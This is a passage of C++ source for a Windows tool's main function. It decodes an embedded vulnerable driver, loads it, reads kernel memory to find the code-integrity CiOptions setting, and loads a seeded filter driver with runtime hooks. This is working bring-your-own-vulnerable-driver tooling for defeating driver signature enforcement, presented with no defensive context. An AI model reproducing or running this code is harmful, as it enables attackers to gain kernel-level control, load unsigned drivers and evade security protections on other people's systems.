        wprintf(L"driver_loaded=%ls module_loaded=%ls\n", attached ? L"True" : L"False", have ? L"True" : L"False");
        wprintf(L"unload_ok=%ls restart_required_to_unload_module=%ls runtime_restore_all_ok=%u runtime_hooks_active=%u\n", ok ? L"True" : L"False", have ? L"True" : L"False", have ? st.runtime_restore_all_ok : 0u, have ? st.runtime_hooks_active : 0u);
        return ok ? 0 : 1;
    }
    if (cmd != L"load" && cmd != g_cmdTestTraces && argc < 3) { PrintUsage(); return 2; }

    std::wstring err;
    std::vector<uint8_t> vulnImage;
    if (!DecodeBlob(kEmbeddedVuln, kEmbeddedVulnSize, vulnImage)) {
        wprintf(L"error: embedded payload missing\n");
        return 1;
    }
    if (!LoadVulnDriver(vulnImage, &err)) {
        wprintf(L"error: %ls\n", err.c_str());
        return 1;
    }
    if (cmd == L"probe") {
        CI_OPTIONS_INFO ci;
        bool found = FindCiOptions(&ci);
        uint64_t ciBase = GetModuleBase(g_ciName.c_str());
        RTL_OSVERSIONINFOW osvi{};
        osvi.dwOSVersionInfoSize = sizeof(osvi);
        if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
        wprintf(L"build=%lu ci_base_found=%ls\n", osvi.dwBuildNumber, ciBase ? L"True" : L"False");
        if (found) {
            wprintf(L"cipolicy_rva=0x%X vsize=0x%X ci_options_offset=0x%X value=0x%X\n",
                    ci.sec.rva, ci.sec.vsize, ci.offset, ci.value);
        } else {
            CI_SECTION_INFO sec;
            if (ciBase && ParseCiPolicySection(ciBase, &sec)) {
                wprintf(L"cipolicy_rva=0x%X vsize=0x%X raw=0x%X\n", sec.rva, sec.vsize, sec.rawsize);
                for (uint32_t off : {0u, 4u, 8u, 12u, 16u}) {
                    uint32_t v = 0;
                    if (ReadKernel(ciBase + sec.rva + off, &v, 4)) wprintf(L"  +0x%X=0x%X\n", off, v);
                }
            } else {
                wprintf(L"cipolicy_section=False\n");
            }
        }
        UnloadVulnDriver();
        return found ? 0 : 1;
    }
    if (cmd == g_cmdTestTraces) {
        UnloadVulnDriver();
        wprintf(L"ok=True\n");
        return 0;
    }
    if (cmd == L"load") {
        if (argc < 3) {
            wprintf(L"error: load requires a seed (1-63 printable ASCII characters)\n");
            return 2;
        }
        std::wstring seed;
        if (argv[2] == std::wstring(L"--stdin")) {
            seed = ReadStdinSeed();
            if (!IsValidSeedW(seed)) {
                WipeString(seed);
                wprintf(L"error: invalid seed: must be 1-63 printable ASCII characters (no control/newline/NUL)\n");
                return 2;
            }
        } else {
            seed = argv[2];
            if (!IsValidSeedW(seed)) {
                WipeString(seed);
                wprintf(L"error: invalid seed: must be 1-63 printable ASCII characters (no control/newline/NUL)\n");
                return 2;
            }
        }
        bool ok = LoadFilter(L"", seed, &err);
        WipeString(seed);
        UnloadVulnDriver();
        if (!ok) {
            wprintf(L"error: %ls\n", err.c_str());
            return 1;
        }
        wprintf(L"driver_loaded=True\n");
        return 0;
    }
    UnloadVulnDriver();
    PrintUsage();
    return 2;
}
